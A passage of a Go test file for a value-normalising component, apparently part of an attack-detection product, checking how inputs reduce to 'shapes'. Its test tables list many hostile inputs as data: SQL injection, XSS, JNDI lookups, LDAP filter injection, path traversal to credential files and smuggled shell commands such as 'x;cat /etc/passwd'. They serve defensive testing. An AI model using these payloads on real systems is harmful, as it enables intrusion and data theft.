			check(spell(w) + " (" + strings.Repeat("1", 1+rng.Intn(4)) + ")")
			n += 3
		}
	}
	if n < 20000 {
		t.Fatalf("only %d values", n)
	}
}

// A keyword that is also an ordinary word, the name of a product or the
// name of a field is kept only where it is part of the syntax of its
// language.
func TestOrdinaryKeywordsOnlyAsSyntax(t *testing.T) {
	v := Product()
	for value, want := range map[string]string{
		// A directory of a drive: after the root of a drive, after "..",
		// after a kept directory.
		"/windows/install":         "/W/W",
		"\\windows\\notes":         "\\W\\W",
		"mac/linux/windows":        "W/W/W",
		"c:\\windows\\win.ini":     "W:\\windows\\win.ini",
		"..\\..\\windows\\win.ini": "..\\..\\windows\\win.ini",
		"c:\\inetpub\\wwwroot\\a":  "W:\\inetpub\\wwwroot\\W",
		// A command that is also a word: with an argument, or as the whole
		// of a substitution.
		"php;python;perl":        "W;W;W",
		"java;python":            "W;W",
		"name;id":                "W;W",
		"size|type|id":           "W|W|W",
		"x;curl":                 "W;W",
		"red&&cat":               "W&&W",
		"a;powershell;b":         "W;W;W",
		"x;python -c 1":          "W;python -W 9",
		"x|perl -e 'a'":          "W|perl -W 'W'",
		"x;curl http://a.b/":     "W;curl http://W.W/",
		"x;powershell -enc aaaa": "W;powershell -W W",
		"x;cat /etc/passwd":      "W;cat /etc/passwd",
		"x;type c:\\a.txt":       "W;type W:\\W.W",
		"x;echo $a":              "W;echo $W",
		"x;sleep 5":              "W;sleep 9",
		"x;id 5":                 "W;W 9",
		"x;type 2;size 3":        "W;W 9;W 9",
		"$(id)":                  "$(id)",
		"`id`":                   "`id`",
		"`id` and more":          "`id` W W",
		"x;whoami":               "W;whoami",
		// A tag: before white space, "/", ">" or the end.
		"a<base":            "W<base",
		"height<base.width": "W<W.W",
		"<form.x":           "<W.W",
		"<form>":            "<form>",
		"<svg/onload=a>":    "<svg/onload=W>",
		// "meta" only with an attribute, "php" only after "<?".
		"<Meta>":                        "<W>",
		"x <meta platforms> y":          "W <W W> W",
		"<meta http-equiv=a content=b>": "<meta W-W=W W=W>",
		"<meta charset=a>":              "<meta W=W>",
		"<php>":                         "<W>",
		"<?php echo 1;?>":               "<?php W 9;?>",
		// A scheme with no "//".
		"JavaScript:Basics":     "W:W",
		"javascript:alert(1)":   "javascript:alert(9)",
		"javascript://x":        "javascript://W",
		"Data:None":             "W:W",
		"data:5":                "W:9",
		"data:text/html,a":      "data:W/W,W",
		"data:;base64,aaaa":     "data:;W,W",
		"jndi:overview":         "W:W",
		"${jndi:rmi://a.b/c}":   "${jndi:W://W.W/W}",
		"${jndi:${lower:l}dap}": "${jndi:${W:W}W}",
		// An attribute of a directory filter: inside a filter.
		"Jon (uid=1000)":           "W (W=9)",
		"(uid=7)":                  "(W=9)",
		"(uid=*)":                  "(uid=*)",
		"a)(uid=b":                 "W)(uid=W",
		"(&(objectclass=a)(cn=b))": "(&(objectclass=W)(cn=W))",
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
}

// A query word that is an ordinary noun makes no form of a query and is
// kept only where a statement has it, or in a value with two forms.
func TestQueryNouns(t *testing.T) {
	v := Product()
	for value, want := range map[string]string{
		"order = 5 and table = 3":               "W = 9 and W = 9",
		"group = 2 or limit = 4":                "W = 9 or W = 9",
		"set = 1 and end = 2":                   "W = 9 and W = 9",
		"case 5 and values = 3":                 "W 9 and W = 9",
		"table 'a' or 'b'":                      "W 'W' or 'W'",
		"limit' or 'a":                          "W' or 'W",
		"1 order by 5--":                        "9 order by 9--",
		"1 group by 2 having 1=1":               "9 group by 9 having 9=9",
		"1' or 1=1 limit 9":                     "9' or 9=9 limit 9",
		"1; drop table t":                       "9; drop table W",
		"1; update t set a=1 where b=2":         "9; update W set W=9 where W=9",
		"1 and case when 1=1 then 1 else 2 end": "9 and case when 9=9 then 9 else 9 end",
		"1); insert into t values (1)--":        "9); insert into W values (9)--",
		"1; waitfor delay '0:0:5'":              "9; waitfor delay '9:9:9'",
		// Two forms: a comment and a comparison.
		"1' or 1=1 from table--": "9' or 9=9 from table--",
		// One form: the noun is a word.
		"1 or table > 1 or x=1": "9 or W > 9 or W=9",
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
}

// A value is dense exactly when its shape is: the answer is read from what
// the shape shows.
func TestDenseIsOfTheShape(t *testing.T) {
	for _, v := range []*Vocabulary{fixtureVocabulary(), Product()} {
		same := func(value []byte) {
			out, dense, _ := Of(nil, value, v)
			if len(out) == 0 {
				return
			}
			again, denseAgain, _ := Of(nil, out, v)
			if !bytes.Equal(out, again) || dense != denseAgain {
				t.Fatalf("%q: shape %q is dense %v, and as a value %q dense %v", value, out, dense, again, denseAgain)
			}
		}
		for _, value := range []string{
			"select from <<<", "delete order !!! ###", "order table' or 'a'='a", "(set) [limit] {end}",
			`C:\Users\maria\Documents\order from system.pdf`, "update all ((( )))", "a' and b' or c' in d'",
		} {
			same([]byte(value))
		}
		rng := rand.New(rand.NewSource(7))
		for range 200000 {
			same(randomValue(rng, 14))
		}
	}
	if _, dense, _ := Of(nil, []byte("select from <<<"), Product()); dense {
		t.Fatal("two words side by side and three marks are dense")
	}
}

// "data" is a scheme before a media type, also in the form a stream wrapper
// has, and a word like any other before an address.
func TestDataBeforeAMediaType(t *testing.T) {
	for value, want := range map[string]string{
		"data:text/html,x":             "data:W/W,W",
		"data://text/plain,fixture":    "data://W/W,W",
		"data://text/plain;base64,eA":  "data://W/W;W,W",
		"data://www.fixture.example/a": "W://W.W.W/W",
		"data://reports/2026":          "W://W/9",
		"my data: text/plain":          "W W: W/W",
	} {
		got, _, _ := Of(nil, []byte(value), Product())
		if string(got) != want {
			t.Errorf("%q gives %q, want %q", value, got, want)
		}
		if !Valid(got, Product()) {
			t.Errorf("the shape %q of %q is not valid", got, value)
		}
	}
}

// A word of a query is kept where a query has it and never where a value
// of its own stands: inside a quoted string, or directly after "=". Which
// side of a quote is the string is read from the punctuation, so a value
// that breaks out of a quote keeps its words.
func TestQueryWordInsideAStringIsNotKept(t *testing.T) {
	v := Product()
	for value, want := range map[string]string{
		// Strings of the value's own.
		"'Else' or 'Maria'":                        "'W' or 'W'",
		`"Western Union" or "MoneyGram"`:           `"W W" W "W"`,
		"name='Null' and city='Union'":             "W='W' and W='W'",
		"select * from users where name='Else'":    "select * from W where W='W'",
		"select 'a' from dual where 'b'='b'":       "select 'W' from W where 'W'='W'",
		"name='x' or 1=1":                          "W='W' or 9=9",
		"'Null' = 'Else":                           "'W' = 'W",
		"'or'='or'":                                "'W'='W'",
		`"O'Brien" or "Else"`:                      `"W'W" or "W"`,
		"1' or '1'='1' union select null,'Else'--": "9' or '9'='9' union select null,'W'--",
		// A value directly after "=".
		"<xml Maria=x version=Else encoding=Null>": "<xml W=W version=W encoding=W>",
		"city=Union and name=Null":                 "W=W and W=W",
		"x' or a=null--":                           "W' or W=W--",
		// What breaks out of a quote is a query as before.
		"x' OR TRUE OR username='y":  "W' OR TRUE OR W='W",
		"x'or'1'='1":                 "W'or'9'='9",
		"admin' or '1'='1'--":        "W' or '9'='9'--",
		"' or ''='":                  "' or ''='",
		"1' and '1' like '1":         "9' and '9' like '9",
		"' union select 'a','b'--":   "' union select 'W','W'--",
		`") or ("a"="a`:              `") or ("W"="W`,
		"a' waitfor delay '0:0:5'--": "W' waitfor delay '9:9:9'--",
		"admin'or true--":            "W'or true--",
		"fixture()' OR a='b":         "W()' OR W='W",
		// Syntax by itself stays inside a string: a call, punctuation.
		"' or sleep(5)='":                  "' or sleep(9)='",
		`<img src="x" onerror="alert(1)">`: `<img src="W" onerror="alert(9)">`,
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
}

// A word that is also a name is kept only in the form its language writes
// it in: a directory of the system in lower case in a path that goes on, a
// file or directory under one only there, a command as a whole substitution
// in lower case, and a function only before a bracket that holds arguments
// and no prose.
func TestNamesThatAreKeywordsNeedTheirForm(t *testing.T) {
	v := Product()
	for value, want := range map[string]string{
		"/Shadow":                      "/W",
		"/shadow":                      "/W",
		"/Self/W":                      "/W/W",
		"/self/service":                "/W/W",
		"/Var/www":                     "/W/W",
		"/ETC/PASSWD":                  "/W/W",
		"/dev":                         "/W",
		"/log/2026":                    "/W/9",
		"/etc/passwd":                  "/etc/passwd",
		"../../etc/shadow":             "../../etc/shadow",
		"/proc/self/environ":           "/proc/self/environ",
		"/var/log/a.log":               "/var/log/W.W",
		"..\\..\\etc\\passwd":          "..\\..\\etc\\passwd",
		"x;cat /etc/passwd":            "W;cat /etc/passwd",
		"`Cat` Stevens":                "`W` W",
		"$(Id)":                        "$(W)",
		"`id`":                         "`id`",
		"$(id)":                        "$(id)",
		"Alert(2 new messages)":        "W(9 W W)",
		"Prompt(see the note below)":   "W(W W W W)",
		"Exec (and a note) (two words": "W (W W W) (W W",
		"alert(1)":                     "alert(9)",
		"alert(document.cookie)":       "alert(document.cookie)",
		"exec(select name from users)": "exec(select W from W)",
		"concat(a, b)":                 "concat(W, W)",
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
}

// Every keyword, written as a name is (with a capital letter), is put where
// a visitor writes a name: inside the quotes of a value that reads as a
// query, after "=" in a tag, alone at the root of a path, between
// backquotes before a word, and before a bracket that holds a note. No
// shape keeps it. The words the values are written around are in lower
// case, so a capital letter followed by a small one in a shape is a name.
func TestNoKeywordIsKeptAsAName(t *testing.T) {
	v := Product()
	// A command that is nothing else ("whoami", "ipconfig") is no name,
	// and a system that runs it does so in any case.
	var words []string
	for _, w := range Keywords() {
		if classes[w]&cShell == 0 {
			words = append(words, w)
		}
	}
	rng := rand.New(rand.NewSource(20261217))
	name := func() string {
		w := words[rng.Intn(len(words))]
		return strings.ToUpper(w[:1]) + w[1:]
	}
	forms := []string{
		"'%s' or '%s'", `"%s %s" or "%s"`, "name='%s' and city='%s'", "select * from users where name='%s'",
		"select id from users where first='%s' and last='%s' order by id", `first="%s" or last="%s"`,
		"where city in ('%s', '%s', '%s')", "<xml lang=%s version=%s encoding=%s>", "<form name=%s action=%s>",
		"/%s", "/%s/%s", "`%s` %s", "%s(2 new messages)", "%s (with %s here)", "ask %s (the %s office) first", "dear %s (see the %s note below) thanks",
		"%s(and %s too)", "'%s %s' <%s@example.org>", "name=%s&city=%s",
	}
	named := func(shape []byte) bool {
		for i := 0; i+1 < len(shape); i++ {
			if shape[i] >= 'A' && shape[i] <= 'Z' && shape[i+1] >= 'a' && shape[i+1] <= 'z' {
				return true
			}
		}
		return false
	}
	for range 20000 {
		form := forms[rng.Intn(len(forms))]
		args := make([]any, strings.Count(form, "%s"))
		for i := range args {
			args[i] = name()
		}
		value := fmt.Sprintf(form, args...)
		got, _, _ := Of(nil, []byte(value), v)
		if named(got) {
			t.Fatalf("%q: the shape %q keeps a name", value, got)
		}
		if !Valid(got, v) {
			t.Fatalf("%q: the shape %q is not valid", value, got)
		}
	}
}

// The pieces a value that reads as code is written with: the keywords, each
// in the ways a person and a program write a word, names, quotes of every
// kind, "=", brackets, comment marks and white space.
var writtenMarks = []string{
	"'", "'", "\"", "\"", "`", "`", "=", "=", " = ", "(", ")", "()", "/*", "*/", "--", "#", ";", ",", " ", " ", " ", "  ", "<", ">", "</", "/", "\\", "..", ".", ":", "://",
	"|", "&", "&&", "$(", "{{", "}}", "{%", "${", "__", "!", "<!--#", "?", "*", "@", "-", "+", "%", "[", "]", "{", "}", "&lt;", "&gt;", "%27", "%20", "\t", "\n",
}

var writtenNames = []string{"alice", "Maria", "x", "a1", "W", "9", "42", "NJ", "fixture", "marker", "caf\xc3\xa9", "%41", "\\x41", "&#65;", "L", "N"}

// writtenPlaced are the words a statement has in a fixed place and the
// words that place is read from.
var writtenPlaced = strings.Fields(`order group by limit offset case when end update set into values drop alter
	create table database schema waitfor delay select union from where or and null`)

// writtenValue is a value of n pieces: marks, names and keywords, the words
// of a statement more often than the others, and after a word often what
// decides its place.
func writtenValue(rng *rand.Rand, n int) []byte {
	words := Keywords()
	var b []byte
	for ; n > 0; n-- {
		switch k := rng.Intn(10); {
		case k < 3:
			b = append(b, writtenMarks[rng.Intn(len(writtenMarks))]...)
		case k < 4:
			b = append(b, writtenNames[rng.Intn(len(writtenNames))]...)
		default:
			w := words[rng.Intn(len(words))]
			if k < 8 {
				w = writtenPlaced[rng.Intn(len(writtenPlaced))]
			}
			switch rng.Intn(8) {
			case 0:
				w = strings.ToUpper(w)
			case 1:
				w = strings.ToUpper(w[:1]) + w[1:]
			case 2:
				w = w[:1] + strings.ToUpper(w[1:])
			}
			b = append(b, w...)
			switch k := rng.Intn(12); {
			case k < 6:
				b = append(b, ' ')
			case k < 8:
				b = append(b, '(')
			case k < 9:
				b = append(b, '=')
			case k < 10:
				b = append(b, "'\"`"[rng.Intn(3)])
			}
		}
	}
	return b
}
